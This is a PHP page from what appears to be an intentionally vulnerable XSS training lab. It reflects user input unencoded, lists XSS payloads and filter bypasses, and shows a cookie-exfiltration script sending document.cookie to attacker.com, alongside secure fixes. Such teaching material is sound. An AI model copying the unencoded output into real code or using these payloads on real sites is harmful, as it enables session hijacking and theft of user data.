<?php
require_once '../includes/config.php';
$page_title = 'Cross-Site Scripting (XSS) Challenge';

$result = '';
$show_source = false;
$show_help = false;

// Handle form submissions
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_POST['show_source'])) {
        $show_source = true;
    } elseif (isset($_POST['show_help'])) {
        $show_help = true;
    } elseif (isset($_POST['user_input'])) {
        $user_input = $_POST['user_input'];
        
        // INTENTIONALLY VULNERABLE XSS CODE
        // This demonstrates reflected XSS vulnerability
        
        // VULNERABLE: Direct output without encoding
        $result = "<h4>Your Input:</h4>";
        $result .= "<div style='background: #f0f0f0; padding: 10px; border: 1px solid #ccc;'>";
        $result .= $user_input; // VULNERABLE LINE - No HTML encoding
        $result .= "</div>";
        
        // Also demonstrate stored XSS simulation
        if (strpos($user_input, '<script>') !== false) {
            $result .= "<div class='alert alert-error'>";
            $result .= "<strong>XSS Detected!</strong> Your script would execute in a real application.";
            $result .= "</div>";
        }
    }
}

require_once '../includes/header.php';
?>

<h2>Cross-Site Scripting (XSS) Challenge <span class="warning-badge">VULNERABLE</span></h2>

<div class="vulnerability-container">
    <div class="challenge-section">
        <h3>User Input Reflection Form</h3>
        <p>Enter any text or HTML content to see how it's reflected on the page:</p>
        
        <form method="POST" action="xss.php">
            <div class="form-group">
                <label for="user_input">Your Input:</label>
                <textarea id="user_input" name="user_input" rows="4" placeholder="Enter your text, HTML, or JavaScript here..."><?php echo isset($_POST['user_input']) ? $_POST['user_input'] : ''; ?></textarea>
            </div>
            <button type="submit" class="btn">Submit Input</button>
            <button type="submit" name="show_source" class="btn btn-secondary">View Source</button>
            <button type="submit" name="show_help" class="btn btn-secondary">Help</button>
        </form>
        
        <?php if ($result): ?>
            <div class="results">
                <?php echo $result; ?>
            </div>
        <?php endif; ?>
    </div>

    <div class="info-section">
        <h3>XSS Testing Payloads</h3>
        <p>Try these XSS payloads to test the vulnerability:</p>
        
        <h4>Basic XSS Tests:</h4>
        <ul>
            <li><code>&lt;script&gt;alert('XSS')&lt;/script&gt;</code> - Basic script injection</li>
            <li><code>&lt;img src=x onerror=alert('XSS')&gt;</code> - Event-based XSS</li>
            <li><code>&lt;svg onload=alert('XSS')&gt;</code> - SVG-based XSS</li>
            <li><code>&lt;iframe src=javascript:alert('XSS')&gt;</code> - iframe injection</li>
        </ul>
        
        <h4>Advanced Payloads:</h4>
        <ul>
            <li><code>&lt;script&gt;document.cookie&lt;/script&gt;</code> - Cookie theft</li>
            <li><code>&lt;script&gt;window.location='http://attacker.com/steal?cookie='+document.cookie&lt;/script&gt;</code> - Cookie exfiltration</li>
            <li><code>&lt;img src=x onerror=fetch('/admin',{method:'POST'})&gt;</code> - CSRF attack</li>
        </ul>
        
        <h4>Filter Bypass Techniques:</h4>
        <ul>
            <li><code>&lt;ScRiPt&gt;alert('XSS')&lt;/ScRiPt&gt;</code> - Case variation</li>
            <li><code>&lt;script&gt;eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))&lt;/script&gt;</code> - Encoding</li>
            <li><code>javascript:alert('XSS')</code> - Protocol handler</li>
        </ul>
        
        <div class="alert alert-warning">
            <strong>Note:</strong> This form intentionally reflects user input without proper sanitization to demonstrate XSS vulnerabilities.
        </div>
    </div>
</div>

<?php if ($show_source): ?>
<div class="source-code">
<h4>Vulnerable PHP Code:</h4>
<pre>
// VULNERABLE CODE - DO NOT USE IN PRODUCTION
$user_input = $_POST['user_input'];
echo $user_input; // Direct output without HTML encoding

// The vulnerability is in the direct output of user-controlled data
// without proper HTML encoding or Content Security Policy.
</pre>

<h4>Secure Alternative:</h4>
<pre>
// SECURE CODE - PROPER HTML ENCODING
$user_input = $_POST['user_input'];
echo htmlspecialchars($user_input, ENT_QUOTES, 'UTF-8');

// Alternative: Using htmlentities()
echo htmlentities($user_input, ENT_QUOTES, 'UTF-8');

// Additional security: Content Security Policy header
header("Content-Security-Policy: default-src 'self'; script-src 'self'");
</pre>
</div>
<?php endif; ?>

<?php if ($show_help): ?>
<div class="help-content">
<h4>Understanding Cross-Site Scripting (XSS)</h4>
<p><strong>What is XSS?</strong></p>
<p>Cross-Site Scripting (XSS) is a web security vulnerability that allows attackers to inject malicious scripts into web pages viewed by other users. When these scripts execute, they run in the context of the victim's browser with the same privileges as the legitimate website.</p>

<h4>Types of XSS:</h4>
<ol>
    <li><strong>Reflected XSS:</strong> Malicious script is reflected off a web server (like this example)</li>
    <li><strong>Stored XSS:</strong> Malicious script is permanently stored on the target server</li>
    <li><strong>DOM-based XSS:</strong> Vulnerability exists in client-side JavaScript code</li>
</ol>

<h4>How to Exploit This Vulnerability:</h4>
<ol>
    <li><strong>Script Injection:</strong> Enter &lt;script&gt;alert('XSS')&lt;/script&gt; to execute JavaScript</li>
    <li><strong>Event Handlers:</strong> Use HTML elements with event handlers like onerror, onload</li>
    <li><strong>Data Exfiltration:</strong> Steal cookies, session tokens, or sensitive data</li>
    <li><strong>Session Hijacking:</strong> Send victim's session cookie to attacker's server</li>
</ol>

<h4>Prevention Techniques:</h4>
<ul>
    <li><strong>Output Encoding:</strong> Use htmlspecialchars() or htmlentities() for HTML output</li>
    <li><strong>Input Validation:</strong> Validate and sanitize all user input</li>
    <li><strong>Content Security Policy (CSP):</strong> Implement CSP headers to restrict script execution</li>
    <li><strong>HttpOnly Cookies:</strong> Prevent JavaScript access to sensitive cookies</li>
    <li><strong>X-XSS-Protection:</strong> Enable browser XSS filtering</li>
</ul>

<h4>Impact of XSS:</h4>
<ul>
    <li>Session hijacking and account takeover</li>
    <li>Sensitive data theft</li>
    <li>Website defacement</li>
    <li>Malware distribution</li>
    <li>Phishing attacks</li>
</ul>

<h4>Real-World XSS Example:</h4>
<p>An attacker could craft a malicious URL like:</p>
<code>http://vulnerable-site.com/search?q=&lt;script&gt;window.location='http://attacker.com/steal?cookie='+document.cookie&lt;/script&gt;</code>
<p>When a victim clicks this link, their session cookie would be sent to the attacker's server.</p>
</div>
<?php endif; ?>

<?php require_once '../includes/footer.php'; ?>
